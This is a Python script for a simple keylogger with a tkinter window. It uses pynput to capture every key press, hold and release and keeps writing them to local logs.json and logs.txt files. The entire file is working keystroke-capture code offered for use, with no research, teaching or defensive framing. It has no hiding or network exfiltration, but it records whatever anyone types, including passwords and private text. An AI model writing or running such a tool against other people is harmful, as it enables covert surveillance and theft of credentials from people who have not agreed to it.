import tkinter as tk
from tkinter import *
from pynput import keyboard
import json

root = tk.Tk()
root.geometry("500x600")
root.title("Keylogger")

key_list = []
x = False
key_strokes = ""

def update_txt_file(text):
    with open('logs.txt', 'w') as f:
        f.write(text)

def update_json_file(key_list):
    with open('logs.json', 'w') as f:
        json.dump(key_list, f, indent=4)

def on_press(key):
    global x, key_list, key_strokes  

    if x == False:
        key_list.append({'Pressed': f'{key}'})
        x = True
    else:
        key_list.append({'Held': f'{key}'})

    update_json_file(key_list)

    # ✅ FIX (string handling)
    key_strokes = key_strokes + str(key)
    update_txt_file(key_strokes)

def on_release(key):
    global x, key_list

    key_list.append({'Released': f'{key}'})
    x = False

    update_json_file(key_list)

def butaction() : 
    print("[+] Running Keylogger Successfully...")
    print("[!] Saving the key logs in 'logs.json'")

    with keyboard.Listener(
        on_press=on_press,
        on_release=on_release) as listener:
        listener.join()

def distroy():
    root.destroy()

empty = Label(root, text="").grid(row=0,column=1)
empty = Label(root, text="").grid(row=1,column=1)
empty = Label(root, text="").grid(row=2,column=1)
empty = Label(root, text="KeyLogger", font = 'Verdana 11 bold').grid(row=3,column=3)
empty = Label(root, text="").grid(row=4,column=1)
empty = Label(root, text="").grid(row=5,column=1)
Button(root, text="Start Keylogger", command=butaction).grid(row=6,column=3)
Button(root, text="Exit", command=distroy).grid(row=9,column=3)
root.mainloop()

